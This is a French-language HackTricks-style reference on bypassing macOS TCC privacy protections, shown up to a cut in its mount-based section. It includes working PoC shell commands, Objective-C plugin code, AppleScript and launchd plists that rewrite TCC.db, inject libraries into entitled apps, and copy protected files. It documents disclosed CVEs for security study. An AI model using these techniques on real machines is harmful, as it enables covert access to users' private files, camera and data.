# <span class="translation-source-anchor" id="contournements-de-macos-tcc"></span><span class="translation-source-anchor" id="macos-tcc-bypasses"></span>Contournements de TCC sur macOS

{{#include ../../../../../banners/hacktricks-training.md}}

Pour le stockage des autorisations TCC et l’attribution de l’émetteur et de la cible dans Automation, consultez la [présentation de TCC sur macOS](../index.html#identify-apple-events-sender-and-target-grants).

## <span class="translation-source-anchor" id="by-functionality"></span>Par fonctionnalité

### <span class="translation-source-anchor" id="write-bypass"></span>Contournement en écriture

Ce n’est pas un contournement, c’est simplement le fonctionnement de TCC : **il ne protège pas contre l’écriture**. Si Terminal **n’a pas accès en lecture au Bureau d’un utilisateur, il peut quand même y écrire** :

```shell-session
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % echo asd > Desktop/lalala
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % cat Desktop/lalala
asd
```

L’**attribut étendu `com.apple.macl`** est ajouté au nouveau **fichier** pour permettre à l’**application créatrice** de le lire.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="tcc-clickjacking"></span>Clickjacking TCC

Il est possible de **placer une fenêtre par-dessus l’invite TCC** pour amener l’utilisateur à l’**accepter** sans s’en rendre compte. Vous trouverez un PoC dans [**TCC-ClickJacking**](https://github.com/breakpointHQ/TCC-ClickJacking)**.**<sup>[[18]](#references)</sup>

<figure><img src="broken-reference" alt=""><figcaption><p><a href="https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg">https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg</a></p></figcaption></figure>

### <span class="translation-source-anchor" id="requête-tcc-par-nom-arbitraire"></span><span class="translation-source-anchor" id="tcc-request-by-arbitrary-name"></span>Demande TCC sous un nom arbitraire

Un attaquant peut **créer des applications portant n’importe quel nom** (par exemple, Finder, Google Chrome...) dans **`Info.plist`** et leur faire demander l’accès à un emplacement protégé par TCC. L’utilisateur pensera que l’application légitime demande cet accès.\
De plus, il est possible de **retirer l’application légitime du Dock et d’y placer la fausse**. Ainsi, lorsque l’utilisateur clique sur la fausse application (qui peut utiliser la même icône), celle-ci peut lancer l’application légitime, demander des autorisations TCC et exécuter un malware, ce qui amène l’utilisateur à croire que l’application légitime a demandé l’accès.<sup>[[2]](#references)</sup>

<figure><img src="https://lh7-us.googleusercontent.com/Sh-Z9qekS_fgIqnhPVSvBRmGpCXCpyuVuTw0x5DLAIxc2MZsSlzBOP7QFeGo_fjMeCJJBNh82f7RnewW1aWo8r--JEx9Pp29S17zdDmiyGgps1hH9AGR8v240m5jJM8k0hovp7lm8ZOrbzv-RC8NwzbB8w=s2048" alt="" width="375"><figcaption></figcaption></figure>

Plus d’informations et un PoC dans :


{{#ref}}
../../../macos-privilege-escalation.md
{{#endref}}

### <span class="translation-source-anchor" id="ssh-bypass"></span>Contournement par SSH

Par défaut, un accès via **SSH disposait de l’« Accès complet au disque »**. Pour désactiver cet accès, SSH doit figurer dans la liste, mais être désactivé (le retirer de la liste ne supprimera pas ces privilèges) :<sup>[[2]](#references)</sup>

![Demande TCC sous un nom arbitraire - Contournement par SSH : par défaut, un accès via SSH disposait de l’« Accès complet au disque ». Pour désactiver cet accès, SSH doit figurer dans la liste, mais être désactivé (le retirer...](<../../../../../images/image (1077).png>)

Vous trouverez ici des exemples montrant comment certains **malwares ont réussi à contourner cette protection** :

- [https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/) <sup>[[9]](#references)</sup>

> [!CAUTION]
> Notez que désormais, pour pouvoir activer SSH, vous avez besoin de l’**Accès complet au disque**

### <span class="translation-source-anchor" id="gestion-des-extensions---cve-2022-26767"></span><span class="translation-source-anchor" id="handle-extensions---cve-2022-26767"></span>Extensions de gestion des fichiers - CVE-2022-26767

L’attribut **`com.apple.macl`** est attribué aux fichiers pour donner à **une certaine application l’autorisation de les lire.** Cet attribut est défini lorsqu’on **glisse-dépose** un fichier sur une application, ou lorsqu’un utilisateur **double-clique** sur un fichier pour l’ouvrir avec l’**application par défaut**.

Par conséquent, un utilisateur pourrait **enregistrer une application malveillante** pour gérer toutes les extensions et appeler Launch Services afin d’**ouvrir** n’importe quel fichier (ce qui donnerait à l’application malveillante l’accès nécessaire pour le lire).<sup>[[23]](#references)</sup>

### iCloud

L’autorisation **`com.apple.private.icloud-account-access`** permet de communiquer avec le service XPC **`com.apple.iCloudHelper`**, qui **fournira des jetons iCloud**.

**iMovie** et **Garageband** disposaient de cette autorisation, ainsi que d’autres qui le permettaient.

Pour plus d’**informations** sur l’exploitation permettant d’**obtenir des jetons iCloud** grâce à cette autorisation, consultez la conférence : [**#OBTS v5.0 : « Ce qui se passe sur votre Mac reste-t-il sur l’iCloud d’Apple ?! » - Wojciech Regula**](https://www.youtube.com/watch?v=_6e2LhmxVc0)<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="fuite-de-données-via-les-noms-de-notification-darwin-des-importateurs-spotlight"></span><span class="translation-source-anchor" id="spotlight-importer-leakage-via-darwin-notification-names"></span>Fuite de données d’un importateur Spotlight par les noms des notifications Darwin

Un importateur Spotlight peut lire le fichier que Spotlight transmet à sa fonction de rappel `GetMetadataForFile`, même lorsqu’un processus ordinaire dépourvu de l’Accès complet au disque ne peut pas le lire. Contrairement à [l’injection de code dans un processus autorisé par TCC](../macos-tcc-credential-and-data-theft.md), cela nécessite un accès local permettant d’installer un importateur et un événement d’indexation Spotlight correspondant. L’importateur est sandboxé, mais les notifications Darwin ne contenant qu’un nom peuvent transmettre des octets à un processus à l’écoute situé hors de cette sandbox. Il s’agit d’un canal de fuite de données, et non d’un moyen pour l’importateur d’obtenir les privilèges root ou d’accéder à des fichiers arbitraires.<sup>[[24]](#references)</sup>

Déclarez le type de fichier cible sous `CFBundleDocumentTypes` → `LSItemContentTypes` dans le fichier `Info.plist` de l’importateur, puis installez le bundle dans `~/Library/Spotlight/` ou dans le répertoire `Contents/Library/Spotlight/` d’une application. Vérifiez son enregistrement avec `mdimport -L`. La [section sur les importateurs Spotlight](../../../../macos-auto-start-locations.md#spotlight-plugins) traite de l’emplacement du bundle et de la correspondance des types de fichiers. L’importateur ne reçoit que les fichiers pour lesquels Spotlight le sélectionne ; un importateur existant a généralement la priorité. Sous macOS 26 Tahoe, `mdimport -i` n’a pas déclenché de manière fiable une indexation récursive immédiate lors des tests rapportés, tandis que `mdimport -r ~/Library/Spotlight/Spotlight.mdimporter` a demandé la réimportation des UTI revendiqués par cet importateur.<sup>[[24]](#references)</sup>

Pour tester le canal, démarrez un écouteur hors de la sandbox avec `notifyutil -w TEST_TEST_TEST`, puis publiez une notification avec `CFNotificationCenterGetDarwinNotifyCenter()`, l’objet `NULL` et `userInfo`. Contrairement à une notification distribuée dotée d’une charge utile `userInfo`, la notification Darwin ne contient que son nom. Pour les données binaires, enregistrez l’écouteur externe pour les noms décimaux de `0` à `255` à l’aide de `notify_register_dispatch` ; associez l’enregistrement de chaque callback à sa valeur en octets. Dans `GetMetadataForFile`, lisez uniquement le `pathToFile` fourni par Spotlight et envoyez chaque octet sous forme de nom de notification décimal :<sup>[[24]](#references)</sup>

```objectivec
NSData *data = readBytes(pathToFile); // helper reading Spotlight's selected file
const uint8_t *bytes = data.bytes;
for (NSUInteger i = 0; i < data.length; i++) {
    CFStringRef name = CFStringCreateWithFormat(NULL, NULL,
                                                 CFSTR("%u"), bytes[i]);
    CFNotificationCenterPostNotification(CFNotificationCenterGetDarwinNotifyCenter(),
                                         name, NULL, NULL, true);
    CFRelease(name);
}
```

L’écouteur reconstruit la séquence d’octets au lieu de lire lui-même le fichier protégé par TCC. Le PoC publié a récupéré les 64 premiers octets de `knowledgeC.db` depuis un terminal sans FDA, avec SIP activé sur macOS 26. Cette méthode a un faible débit et ne permet pas de copier de gros volumes de manière fiable : Spotlight peut ne pas indexer ou réindexer un fichier cible, et des instances de l’importateur exécutées simultanément peuvent entrelacer leurs flux de notifications. Consultez [Débogage et contournement de la sandbox macOS](../../macos-sandbox/macos-sandbox-debug-and-bypass/) pour découvrir d’autres mécanismes de franchissement des limites de la sandbox.<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="ktccserviceappleevents--automation"></span>kTCCServiceAppleEvents / Automatisation

Une app disposant de l’autorisation **`kTCCServiceAppleEvents`** pourra **contrôler d’autres apps**. Cela signifie qu’elle pourrait **exploiter les autorisations accordées aux autres apps**.<sup>[[2]](#references)</sup>

Pour en savoir plus sur les Apple Scripts, consultez :


{{#ref}}
macos-apple-scripts.md
{{#endref}}

Par exemple, si une app dispose de **l’autorisation d’automatisation sur `iTerm`**, dans cet exemple, **`Terminal`** a accès à iTerm :

<figure><img src="../../../../../images/image (981).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="over-iterm"></span>Via iTerm

Terminal, qui ne dispose pas de FDA, peut appeler iTerm, qui en dispose, et l’utiliser pour effectuer des actions :

```applescript:iterm.script
tell application "iTerm"
    activate
    tell current window
        create tab with default profile
    end tell
    tell current session of current window
        write text "cp ~/Desktop/private.txt /tmp"
    end tell
end tell
```

```bash
osascript iterm.script
```

#### <span class="translation-source-anchor" id="over-finder"></span>Via Finder

Ou, si une application a accès à Finder, elle pourrait exécuter un script comme celui-ci :

```applescript
set a_user to do shell script "logname"
tell application "Finder"
set desc to path to home folder
set copyFile to duplicate (item "private.txt" of folder "Desktop" of folder a_user of item "Users" of disk of home) to folder desc with replacing
set t to paragraphs of (do shell script "cat " & POSIX path of (copyFile as alias)) as text
end tell
do shell script "rm " & POSIX path of (copyFile as alias)
```

## <span class="translation-source-anchor" id="by-app-behaviour"></span>Selon le comportement de l’application

### CVE-2020–9934 - TCC <a href="#c19b" id="c19b"></a>

Le **démon tccd** en espace utilisateur utilisait la variable **`HOME`** de l’**env** pour accéder à la base de données TCC des utilisateurs à l’emplacement : **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`**

Selon [cette publication Stack Exchange](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686) et puisque le démon TCC s’exécute via `launchd` dans le domaine de l’utilisateur actuel, il est possible de **contrôler toutes les variables d’environnement** qui lui sont transmises.<sup>[[19]](#references)</sup>\
Ainsi, un **attaquant pourrait définir `$HOME` comme variable d’environnement** dans **`launchctl`** pour la faire pointer vers un **répertoire** **contrôlé**, **redémarrer** le démon **TCC**, puis **modifier directement la base de données TCC** afin de s’accorder **toutes les autorisations TCC disponibles** sans jamais afficher d’invite à l’utilisateur final.<sup>[[1]](#references)</sup>\
PoC :

```bash
# reset database just in case (no cheating!)
$> tccutil reset All
# mimic TCC's directory structure from ~/Library
$> mkdir -p "/tmp/tccbypass/Library/Application Support/com.apple.TCC"
# cd into the new directory
$> cd "/tmp/tccbypass/Library/Application Support/com.apple.TCC/"
# set launchd $HOME to this temporary directory
$> launchctl setenv HOME /tmp/tccbypass
# restart the TCC daemon
$> launchctl stop com.apple.tccd && launchctl start com.apple.tccd
# print out contents of TCC database and then give Terminal access to Documents
$> sqlite3 TCC.db .dump
$> sqlite3 TCC.db "INSERT INTO access
                   VALUES('kTCCServiceSystemPolicyDocumentsFolder',
                   'com.apple.Terminal', 0, 1, 1,
X'fade0c000000003000000001000000060000000200000012636f6d2e6170706c652e5465726d696e616c000000000003',
                   NULL,
                   NULL,
                   'UNUSED',
                   NULL,
                   NULL,
                   1333333333333337);"
# list Documents directory without prompting the end user
$> ls ~/Documents
```

### CVE-2021-30761 - Notes

Notes avait accès à des emplacements protégés par TCC, mais une note nouvellement créée était **stockée dans un emplacement non protégé**. Un attaquant pouvait donc demander à Notes de copier un fichier protégé dans une note, puis accéder aux données ainsi obtenues depuis l’emplacement non protégé :

<figure><img src="../../../../../images/image (476).png" alt=""><figcaption></figcaption></figure>

### CVE-2021-30782 - Translocation

Le binaire `/usr/libexec/lsd`, avec la bibliothèque `libsecurity_translocate`, disposait de l’entitlement `com.apple.private.nullfs_allow`, qui lui permettait de créer un montage **nullfs**, ainsi que de l’entitlement `com.apple.private.tcc.allow` avec **`kTCCServiceSystemPolicyAllFiles`** pour accéder à tous les fichiers.

Il était possible d’ajouter l’attribut de quarantaine à « Library », d’appeler le service XPC **`com.apple.security.translocation`**, puis Library était mappé vers **`$TMPDIR/AppTranslocation/d/d/Library`**, où tous les documents qu’il contenait pouvaient être **accessibles**.

### <span class="translation-source-anchor" id="cve-2024-44131---fileprovider-symlink-race"></span>CVE-2024-44131 - Course aux liens symboliques dans FileProvider

Les applications qui confient des opérations sur les fichiers à un **helper privilégié** (ici **`fileproviderd`** / `Files.app`) copient ou déplacent des éléments **pour le compte de l’utilisateur** : la copie s’exécute donc avec les privilèges du helper plutôt qu’avec ceux de l’appelant.

Jamf Threat Labs a montré que la validation des liens symboliques effectuée avant l’opération pouvait être **prise de vitesse par une condition de concurrence** : au lieu de placer le lien symbolique sur le **dernier** composant du chemin (qui est vérifié), l’attaquant remplace un répertoire **intermédiaire** du chemin **après que la copie a déjà commencé**. Le helper privilégié suit alors le lien contrôlé par l’attaquant et lit ou écrit dans des emplacements protégés par TCC **sans jamais afficher de demande d’autorisation**.<sup>[[5]](#references)</sup>

Les répertoires qui ne sont **pas** protégés par un UUID aléatoire dans leur chemin (par exemple `~/Library/Mobile Documents/com~apple~CloudDocs`) sont les cibles les plus faciles, car l’attaquant peut prédire le chemin complet sur lequel exploiter la condition de concurrence.

> [!TIP]
> Voici le schéma général à rechercher : **tout processus privilégié qui résout un chemin plus d’une fois** (vérification suivie de l’utilisation, ou résolution séparée de la source et de la destination par `rename()`/`copyfile()`) peut être pris de vitesse en remplaçant un répertoire au milieu du chemin. Seuls `O_NOFOLLOW_ANY`, `openat()` sur un descripteur de fichier de répertoire déjà ouvert, ou `realpath()` suivi d’une nouvelle validation éliminent réellement cette fenêtre d’exploitation.

Plus d’informations dans [**l’analyse de Jamf Threat Labs**](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/).<sup>[[5]](#references)</sup>

### SQLITE_SQLLOG_DIR

`libsqlite3` peut être compilé avec `SQLITE_ENABLE_SQLLOG`, ce qui ajoute un mécanisme de journalisation piloté par des variables d’environnement ([documentation en amont de `test_sqllog.c`](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)) :<sup>[[6]](#references)</sup>

- **`SQLITE_SQLLOG_DIR=path`** – pour **chaque base de données ouverte**, **une copie du fichier de la base de données** et un journal des instructions SQL sont écrits dans `path` (le répertoire doit déjà exister).
- **`SQLITE_SQLLOG_REUSE_FILES=0`** – effectuer **une nouvelle copie à chaque fois** qu’une base de données est ouverte ou attachée, au lieu de réutiliser une copie existante.
- **`SQLITE_SQLLOG_CONDITIONAL`** – ne journaliser une connexion que si un fichier `<database>-sqllog` existe à côté de la base de données principale.

Si vous pouvez injecter cette variable dans un processus disposant de **FDA** et ouvrant des bases de données SQLite, celui-ci **copiera ces bases de données protégées** dans un répertoire que vous contrôlez. Comme le nom du fichier de destination est dérivé de données contrôlées par l’attaquant, un **lien symbolique placé à la destination** transforme ce même mécanisme en **écriture dans un fichier arbitraire** avec les privilèges du processus cible.

### **SQLITE_AUTO_TRACE**

Si la variable d’environnement **`SQLITE_AUTO_TRACE`** est définie, la bibliothèque **`libsqlite3.dylib`** commencera à **journaliser** toutes les requêtes SQL. De nombreuses applications utilisaient cette bibliothèque, ce qui permettait de journaliser toutes leurs requêtes SQLite.<sup>[[22]](#references)</sup>

Plusieurs applications Apple utilisaient cette bibliothèque pour accéder à des informations protégées par TCC.

```bash
# Set this env variable everywhere
launchctl setenv SQLITE_AUTO_TRACE 1
```

### <span class="translation-source-anchor" id="hunting-for-env-var-driven-file-writes"></span>Recherche d’écritures de fichiers déclenchées par des variables d’environnement

Les deux entrées précédentes sont des exemples de la même technique générale, et il vaut la peine d’en chercher d’autres : **les frameworks chargés dans des applications disposant de privilèges TCC exposent souvent des variables d’environnement de débogage ou de journalisation qui amènent le processus à créer un fichier à un chemin contrôlé par l’appelant**.

Procédure pour les trouver :

1. Choisissez une cible disposant de FDA ou d’une autre autorisation TCC intéressante (`Music`, `TV`, `Terminal`, agents MDM...) et listez les frameworks auxquels elle est liée (`otool -L`, `vmmap`).
2. Recherchez les chaînes `getenv` dans ces frameworks : `strings -a /System/Library/Frameworks/<X>.framework/<X> | grep -iE '^[A-Z0-9_]{6,}$'`.
3. Définissez les variables candidates au moyen de `launchctl setenv NAME /path/you/control`, lancez l’application et observez son activité sur le système de fichiers avec `fs_usage -w -f filesys <pid>` ou `sudo fs_usage | grep <path>`.
4. Si le processus **crée ou renomme** un fichier dans votre répertoire, vous disposez d’une primitive d’écriture : faites pointer la destination vers un lien symbolique (ou exploitez une condition de concurrence sur un répertoire intermédiaire, comme dans CVE-2024-44131 ci-dessus) pour rediriger l’opération vers `~/Library/Application Support/com.apple.TCC/TCC.db`.

> [!TIP]
> Deux éléments limitent cette technique. Premièrement, **les variables `DYLD_*` sont ignorées pour les binaires utilisant le hardened runtime**, sauf si l’application inclut l’[autorisation `com.apple.security.cs.allow-dyld-environment-variables`](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables) (« une valeur booléenne indiquant si l’application peut être affectée par les variables d’environnement de l’éditeur de liens dynamique, que vous pouvez utiliser pour injecter du code dans le processus de votre application ») — voir aussi [Notarisation : le hardened runtime](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/). Deuxièmement, Apple supprime les variables de débogage propres à chaque framework lorsqu’elles sont signalées : une variable qui fonctionnait sur une version de macOS a donc souvent disparu dans la suivante. Si une application refuse silencieusement de démarrer après que vous en avez défini une, considérez que cette variable est déjà filtrée.<sup>[[7]](#references)[[8]](#references)</sup>

Consultez [Détournement de Dyld sur macOS et DYLD_INSERT_LIBRARIES](../../../macos-proces-abuse/macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md) pour la technique équivalente utilisant des variables de l’éditeur de liens.

### Apple Remote Desktop

En tant que root, vous pouviez activer ce service ; **l’agent ARD disposait alors d’un accès complet au disque**, ce qu’un utilisateur pouvait exploiter pour lui faire copier une nouvelle **base de données TCC utilisateur**.

## <span class="translation-source-anchor" id="by-nfshomedirectory"></span>Par **NFSHomeDirectory**

TCC utilise une base de données dans le dossier HOME de l’utilisateur pour contrôler l’accès aux ressources propres à cet utilisateur, à l’emplacement **$HOME/Library/Application Support/com.apple.TCC/TCC.db**.\
Par conséquent, si l’utilisateur parvient à redémarrer TCC avec une variable d’environnement $HOME pointant vers un **autre dossier**, il peut créer une nouvelle base de données TCC dans **/Library/Application Support/com.apple.TCC/TCC.db** et amener TCC à accorder n’importe quelle autorisation TCC à n’importe quelle application.

> [!TIP]
> Notez qu’Apple utilise le paramètre stocké dans le profil de l’utilisateur, dans l’attribut **`NFSHomeDirectory`**, pour la **valeur de `$HOME`**. Si vous compromettez une application autorisée à modifier cette valeur (**`kTCCServiceSystemPolicySysAdminFiles`**), vous pouvez **exploiter** cette option pour contourner TCC.

### [CVE-2020–9934 - TCC](#c19b) <a href="#c19b" id="c19b"></a>

### [CVE-2020-27937 - Directory Utility](#cve-2020-27937-directory-utility-1)

### CVE-2021-30970 - Powerdir

Le **premier POC** utilise [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/) et [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/) pour modifier le dossier **HOME** de l’utilisateur.

1. Obtenez un blob _csreq_ pour l’application cible.
2. Placez un faux fichier _TCC.db_ contenant l’accès requis et le blob _csreq_.
3. Exportez l’entrée Directory Services de l’utilisateur avec [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/).
4. Modifiez l’entrée Directory Services pour changer le répertoire personnel de l’utilisateur.
5. Importez l’entrée Directory Services modifiée avec [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/).
6. Arrêtez le processus _tccd_ de l’utilisateur et redémarrez le processus.

Le second POC utilisait **`/usr/libexec/configd`**, qui avait `com.apple.private.tcc.allow` avec la valeur `kTCCServiceSystemPolicySysAdminFiles`.\
Il était possible d’exécuter **`configd`** avec l’option **`-t`** : un attaquant pouvait spécifier un **Bundle personnalisé à charger**. L’exploit **remplace** donc la méthode de modification du répertoire personnel de l’utilisateur utilisant **`dsexport`** et **`dsimport`** par une **injection de code dans `configd`**.

Pour plus d’informations, consultez le [**rapport original**](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/).<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="by-process-injection"></span>Par injection de processus

Il existe différentes techniques pour injecter du code dans un processus et exploiter ses privilèges TCC :


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

En outre, la technique d’injection de processus la plus courante pour contourner TCC passe par les **plugins (chargement de bibliothèques)**.\
Les plugins sont du code supplémentaire, généralement sous forme de bibliothèques ou de fichiers plist, qui sera **chargé par l’application principale** et s’exécutera dans son contexte. Par conséquent, si l’application principale avait accès à des fichiers soumis aux restrictions de TCC (grâce à des autorisations accordées ou à des entitlements), le **code personnalisé y aura également accès**.

### CVE-2020-27937 - Directory Utility

L’application `/System/Library/CoreServices/Applications/Directory Utility.app` disposait de l’entitlement **`kTCCServiceSystemPolicySysAdminFiles`**, chargeait des plugins avec l’extension **`.daplug`** et **n’utilisait pas le mode durci** du runtime.

Pour exploiter cette CVE, le **`NFSHomeDirectory`** est **modifié** (en abusant de l’entitlement précédent) afin de **prendre le contrôle de la base de données TCC de l’utilisateur** et de contourner TCC.

Pour plus d’informations, consultez le [**rapport original**](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/).<sup>[[12]](#references)</sup>

### CVE-2020-29621 - Coreaudiod

Le binaire **`/usr/sbin/coreaudiod`** disposait des entitlements `com.apple.security.cs.disable-library-validation` et `com.apple.private.tcc.manager`. Le premier **permettait l’injection de code** et le second lui donnait accès à la **gestion de TCC**.

Ce binaire permettait de charger des **plugins tiers** depuis le dossier `/Library/Audio/Plug-Ins/HAL`. Il était donc possible de **charger un plugin et d’abuser des permissions TCC** avec cette PoC :<sup>[[13]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <Security/Security.h>

extern void TCCAccessSetForBundleIdAndCodeRequirement(CFStringRef TCCAccessCheckType, CFStringRef bundleID, CFDataRef requirement, CFBooleanRef giveAccess);

void add_tcc_entry() {
    CFStringRef TCCAccessCheckType = CFSTR("kTCCServiceSystemPolicyAllFiles");

    CFStringRef bundleID = CFSTR("com.apple.Terminal");
    CFStringRef pureReq = CFSTR("identifier \"com.apple.Terminal\" and anchor apple");
    SecRequirementRef requirement = NULL;
    SecRequirementCreateWithString(pureReq, kSecCSDefaultFlags, &requirement);
    CFDataRef requirementData = NULL;
    SecRequirementCopyData(requirement, kSecCSDefaultFlags, &requirementData);

    TCCAccessSetForBundleIdAndCodeRequirement(TCCAccessCheckType, bundleID, requirementData, kCFBooleanTrue);
}

__attribute__((constructor)) static void constructor(int argc, const char **argv) {

    add_tcc_entry();

    NSLog(@"[+] Exploitation finished...");
    exit(0);
```

Pour plus d'informations, consultez le [**rapport original**](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/).<sup>[[13]](#references)</sup>

### <span class="translation-source-anchor" id="device-abstraction-layer-dal-plug-ins"></span>Plug-ins de la couche d'abstraction des périphériques (DAL)

Les applications système qui ouvrent un flux de caméra via Core Media I/O (applications dotées de **`kTCCServiceCamera`**) chargent **ces plug-ins dans leur processus** depuis `/Library/CoreMediaIO/Plug-Ins/DAL` (un emplacement non soumis aux restrictions de SIP).

Il suffit d'y placer une bibliothèque dotée du **constructeur** habituel pour **injecter du code**.

Plusieurs applications Apple étaient vulnérables à cette technique.

### Firefox

L'application Firefox disposait des entitlements `com.apple.security.cs.disable-library-validation` et `com.apple.security.cs.allow-dyld-environment-variables` :<sup>[[14]](#references)</sup>

```xml
codesign -d --entitlements :- /Applications/Firefox.app
Executable=/Applications/Firefox.app/Contents/MacOS/firefox

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "https://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.cs.allow-unsigned-executable-memory</key>
    <true/>
    <key>com.apple.security.cs.disable-library-validation</key>
    <true/>
    <key>com.apple.security.cs.allow-dyld-environment-variables</key><true/>
    <true/>
    <key>com.apple.security.device.audio-input</key>
    <true/>
    <key>com.apple.security.device.camera</key>
    <true/>
    <key>com.apple.security.personal-information.location</key>
    <true/>
    <key>com.apple.security.smartcard</key>
    <true/>
</dict>
</plist>
```

Pour plus d’informations sur la façon d’exploiter facilement cette vulnérabilité, [**consultez le rapport original**](https://wojciechregula.blog/post/how-to-rob-a-firefox/).<sup>[[14]](#references)</sup>

### CVE-2020-10006

Le binaire `/system/Library/Filesystems/acfs.fs/Contents/bin/xsanctl` disposait des entitlements **`com.apple.private.tcc.allow`** et **`com.apple.security.get-task-allow`**, ce qui permettait d’injecter du code dans le processus et d’utiliser les privilèges TCC.

### CVE-2023-26818 - Telegram

Telegram disposait des entitlements **`com.apple.security.cs.allow-dyld-environment-variables`** et **`com.apple.security.cs.disable-library-validation`**. Il était donc possible de l’exploiter pour **accéder à ses permissions**, notamment pour enregistrer avec la caméra. Vous pouvez [**trouver le payload dans l’article**](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/).<sup>[[15]](#references)</sup>

Notez que, pour utiliser la variable d’environnement afin de charger une bibliothèque, un **plist personnalisé** a été créé pour injecter cette bibliothèque, et **`launchctl`** a été utilisé pour le lancer :<sup>[[15]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
       <key>Label</key>
        <string>com.telegram.launcher</string>
        <key>RunAtLoad</key>
        <true/>
        <key>EnvironmentVariables</key>
        <dict>
          <key>DYLD_INSERT_LIBRARIES</key>
          <string>/tmp/telegram.dylib</string>
        </dict>
        <key>ProgramArguments</key>
        <array>
  <string>/Applications/Telegram.app/Contents/MacOS/Telegram</string>
        </array>
        <key>StandardOutPath</key>
        <string>/tmp/telegram.log</string>
        <key>StandardErrorPath</key>
        <string>/tmp/telegram.log</string>
</dict>
</plist>
```

```bash
launchctl load com.telegram.launcher.plist
```

## <span class="translation-source-anchor" id="by-open-invocations"></span>Par des invocations de open

Il est possible d’invoquer **`open`** même depuis une sandbox.

### <span class="translation-source-anchor" id="terminal-scripts"></span>Scripts Terminal

Il est assez courant d’accorder l’**accès complet au disque (FDA)** au terminal, du moins sur les ordinateurs utilisés par des personnes travaillant dans la technologie. Il est alors possible d’invoquer des scripts **`.terminal`** avec celui-ci.

Les scripts **`.terminal`** sont des fichiers plist, comme celui-ci, dont la clé **`CommandString`** contient la commande à exécuter :

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
    <key>CommandString</key>
    <string>cp ~/Desktop/private.txt /tmp/;</string>
    <key>ProfileCurrentVersion</key>
    <real>2.0600000000000001</real>
    <key>RunCommandAsShell</key>
    <false/>
    <key>name</key>
    <string>exploit</string>
    <key>type</key>
    <string>Window Settings</string>
</dict>
</plist>
```

Une application pourrait écrire un script de terminal dans un emplacement tel que /tmp et le lancer avec une commande telle que :

```objectivec
// Write plist in /tmp/tcc.terminal
[...]
NSTask *task = [[NSTask alloc] init];
NSString * exploit_location = @"/tmp/tcc.terminal";
task.launchPath = @"/usr/bin/open";
task.arguments = @[@"-a", @"/System/Applications/Utilities/Terminal.app",
exploit_location]; task.standardOutput = pipe;
[task launch];
```

## <span class="translation-source-anchor" id="by-mounting"></span>Par montage

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 - contournement de TCC par mount_apfs et élévation de privilèges

**Tout utilisateur** (même sans privilèges) peut créer et monter un instantané Time Machine et **accéder à TOUS les fichiers** de cet instantané.\
Le **seul privilège** requis est que l’application utilisée (comme `Terminal`) dispose d’un accès **Full Disk Access** (FDA) (`kTCCServiceSystemPolicyAllfiles`), qui doit être accordé par un administrateur.<sup>[[2]](#references)</sup>

```bash
# Create snapshot
tmutil localsnapshot

# List snapshots
tmutil listlocalsnapshots /
Snapshots for disk /:
com.apple.TimeMachine.2023-05-29-001751.local

# Generate folder to mount it
cd /tmp # I didn it from this folder
mkdir /tmp/snap

# Mount it, "noowners" will mount the folder so the current user can access everything
/sbin/mount_apfs -o noowners -s com.apple.TimeMachine.2023-05-29-001751.local /System/Volumes/Data /tmp/snap

# Access it
ls /tmp/snap/Users/admin_user # This will work
```

Une explication plus détaillée peut être [**trouvée dans le rapport original**](https://theevilbit.github.io/posts/cve_2020_9771/)**.**<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="cve-2021-1784--cve-2021-30808---monter-par-dessus-le-fichier-tcc"></span><span class="translation-source-anchor" id="cve-2021-1784--cve-2021-30808---mount-over-tcc-file"></span>CVE-2021-1784 & CVE-2021-30808 - Montage par-dessus le fichier TCC

Même si le fichier de la base de données TCC est protégé, il était possible de **monter par-dessus le répertoire** un nouveau fichier TCC.db :

```bash
# CVE-2021-1784
## Mount over Library/Application\ Support/com.apple.TCC
hdiutil attach -owners off -mountpoint Library/Application\ Support/com.apple.TCC test.dmg

